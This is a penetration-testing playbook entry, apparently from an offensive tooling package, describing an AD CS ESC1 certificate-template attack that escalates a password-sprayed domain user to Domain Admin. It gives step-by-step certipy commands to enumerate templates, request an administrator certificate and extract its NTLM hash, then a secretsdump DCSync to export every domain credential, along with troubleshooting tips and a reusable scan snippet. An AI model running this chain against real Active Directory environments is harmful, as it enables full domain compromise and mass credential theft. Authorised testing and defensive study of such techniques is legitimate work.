# [2026-03] AD CS ESC1 Certificate Template Abuse → Domain Admin

## Scenario category
Penetration testing / AD attack

## Objective overview
Use the ESC1 vulnerable template in AD CS Certificate Services to obtain a Domain Admin certificate as a regular domain user, and finally DCSync all credentials.

## Full execution chain

1. Obtain credentials for a regular domain user (via password spraying)
2. Enumerate the AD CS configuration with certipy
   ```bash
   certipy find -u user@domain.local -p 'Password123' -dc-ip 10.0.0.1
   ```
3. Find the ESC1 vulnerable template (allows any SAN, can be requested by low-privilege users)
4. Request a certificate as Domain Admin
   ```bash
   certipy req -u user@domain.local -p 'Password123' \
     -ca CORP-CA -template VulnTemplate \
     -upn administrator@domain.local -dc-ip 10.0.0.1
   ```
5. Authenticate with the certificate to obtain the NTLM Hash
   ```bash
   certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
   ```
6. DCSync to export all credentials
   ```bash
   secretsdump.py domain.local/administrator@10.0.0.1 -hashes :NTLM_HASH
   ```

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| certipy find times out | LDAP connection blocked by a firewall | use the -ns parameter to specify the DNS | 20min |
| Certificate request rejected | the template requires Manager Approval | switch to another template that does not require approval | 10min |
| auth fails with KDC_ERR_PADATA | DC time is not synchronized | synchronize time with ntpdate and retry | 5min |

## Toolchain findings
- certipy is the tool of choice for AD CS attacks; it is more convenient than Certify.exe (pure Python, runs directly on Kali)
- DNS resolution must be correct, otherwise Kerberos authentication will fail

## Key code/commands
See the execution chain above.

## Reusable patterns/script snippets
```bash
# One-shot AD CS quick check
certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC" -stdout | grep -A5 "ESC"
```

## Improvement suggestions for this package
- certipy has been added to the Kali bootstrap manifest ✓
- routing.md already has the "Certipy/AD CS" routing ✓

## Evolution actions
- [x] No update needed (already covered)

## Environment info
- Kali 2026.1, certipy 4.8.2
- Target: Windows Server 2022, AD CS deployed
- Domain functional level: 2016
